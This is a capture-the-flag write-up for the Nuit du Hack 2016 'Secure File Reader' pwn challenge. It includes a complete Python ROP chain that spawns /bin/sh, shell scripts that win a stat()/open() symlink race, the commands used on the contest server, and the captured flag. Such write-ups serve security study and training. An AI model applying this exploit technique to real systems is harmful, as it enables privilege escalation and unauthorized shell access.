---
title: Nuit du Hack 2016 Quals - Secure File Reader - Pwn200 - Writeup
tags: [ctf, pwn]
---

Hi,

I'm a member of the Tunisian CTF team Pwnium. We were ranked #31 in this CTF! 
Nice rank for a team of 2 members, right?

I hope we will do better in the next CTF ;)

The binary takes a filename as argument and checks if the file size is less than 4096. If so, it dumps the file's content to a buffer; otherwise, the program prints an error message.

Using GDB, let's try to make the program accept a big file size. To do this I changed the value returned by the check_size function to 1.

```bash
(python -c 'print "A"*4200') > /tmp/big
gdb pwn
gdb-peda$ b *0x08048F1A
gdb-peda$ r /tmp/big
gdb-peda$ set $eax=1
gdb-peda$ c
Stopped reason: SIGSEGV
0x41414141 in ?? ()
gdb-peda$ i r eip
eip 0x41414141 0x41414141
```

<!--more-->

Great, we have a segmentation fault. 4128 bytes is enough to overflow the return address.

The stack is not executable.

```bash
gdb-peda$ vmmap stack
Start      End        Perm Name
0xfffdd000 0xffffe000 rw-p [stack]
```

  
The system and execve functions do not exist in the binary, so we can't do much with ret2libc.

```bash
readelf -s pwn | grep system
   702: 080d76e0    36 OBJECT  LOCAL  DEFAULT   10 system_dirs
   703: 080d76cc    16 OBJECT  LOCAL  DEFAULT   10 system_dirs_len
readelf -s pwn | grep exec
   890: 080bc800  2311 FUNC    LOCAL  DEFAULT    6 execute_cfa_program
   894: 080bd940  1884 FUNC    LOCAL  DEFAULT    6 execute_stack_op
  1186: 0809e580    88 FUNC    GLOBAL DEFAULT    6 _dl_make_stack_executable
  2209: 080ee9f4     4 OBJECT  GLOBAL DEFAULT   24 _dl_make_stack_executable
```

_dl_make_stack_executable is an interesting function and can be used to mark the stack as executable, but I will do the job in a simpler way.

Time for ROP ;)

The binary is statically linked with libc, so there is a high probability of finding a ROP chain that calls the execve syscall. I used ROPgadget to generate a ROP chain. When testing it I got a SIGSEGV at 0x00000000, because the gadgets contain NULL bytes.

The xor eax, eax; ret gadgets are located at offsets containing NULL bytes. For this reason I had to resolve this issue manually. To go further, I replaced the xor eax, eax; ret gadget with the following 2 gadgets: mov eax, 0xffffffff; ret; and inc eax; ret. This overflows the EAX register, and the value becomes 0.

  
The final ROP chain I made was the following:


```python
from struct import pack

# Padding goes here
p = "A"*4124

p += pack('<I', 0x0807270a) # pop edx ; ret
p += pack('<I', 0x080ee060) # @ .data
p += pack('<I', 0x080beb26) # pop eax ; ret
p += '/bin'
p += pack('<I', 0x0809dead) # mov dword ptr [edx], eax ; ret
p += pack('<I', 0x0807270a) # pop edx ; ret
p += pack('<I', 0x080ee064) # @ .data + 4
p += pack('<I', 0x080beb26) # pop eax ; ret
p += '//sh'
p += pack('<I', 0x0809dead) # mov dword ptr [edx], eax ; ret
p += pack('<I', 0x0807270a) # pop edx ; ret
p += pack('<I', 0x080ee068) # @ .data + 8
#p += pack('<I', 0x08054700) # xor eax, eax ; ret  -> Issue here

p += pack('<I', 0x0804fc64)
p += pack('<I', 0x0807f15f)

p += pack('<I', 0x0809dead) # mov dword ptr [edx], eax ; ret
p += pack('<I', 0x080481d1) # pop ebx ; ret
p += pack('<I', 0x080ee060) # @ .data
p += pack('<I', 0x08072731) # pop ecx ; pop ebx ; ret
p += pack('<I', 0x080ee068) # @ .data + 8
p += pack('<I', 0x080ee060) # padding without overwrite ebx
p += pack('<I', 0x0807270a) # pop edx ; ret
p += pack('<I', 0x080ee068) # @ .data + 8
#p += pack('<I', 0x08054700) # xor eax, eax ; ret -> Issue here

p += pack('<I', 0x0804fc64)
p += pack('<I', 0x0807f15f)

p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x0807f15f) # inc eax ; ret
p += pack('<I', 0x08049501) # int 0x80
p += pack('<I', 0xdeadbeef) # deadbeef

f = open('/tmp/payload','wb')
f.write(p)
f.close()
```

Now, how do we make the program accept the created payload? The program uses the stat() function to read the file size. This made me think of a race condition. The idea is to provide a symlink to a small file at the beginning; then, after the program executes the stat() function and before it executes the open() function, I point the symlink to the payload (big file). To do this I used the following 2 scripts:

  
race1.sh file

```bash
#!/bin/sh
for i in `seq 10000`
do
cp /tmp/small /tmp/flag
rm /tmp/flag
ln -s /tmp/payload /tmp/flag
rm /tmp/a
done
```

race2.sh file

```bash
#!/bin/sh
for i in `seq 10000`
do
/home/chall/pwn /tmp/flag
done
```

Copy all the necessary files to the server using SCP.

```bash
scp  -P 55552 /tmp/payload chall@securefilereader.quals.nuitduhack.com:/tmp
scp  -P 55552 /tmp/race1.sh chall@securefilereader.quals.nuitduhack.com:/tmp
scp  -P 55552 /tmp/race2.sh chall@securefilereader.quals.nuitduhack.com:/tmp
scp  -P 55552 /tmp/small chall@securefilereader.quals.nuitduhack.com:/tmp

```

Put everything together:

```
cd /tmp
(sh race1.sh &) && sh race2.sh
```


And after a few seconds you get a shell for you and your family for free :D

  

```bash
$ id
uid=1001(chall) gid=1001(chall) egid=1000(chall_pwned) groups=1000(chall_pwned),1001(chall)
$ cat /home/chall/flag
rUN!RuN$RUn!Y0U$W1N_TH3_R4c3
$
```

That's all!
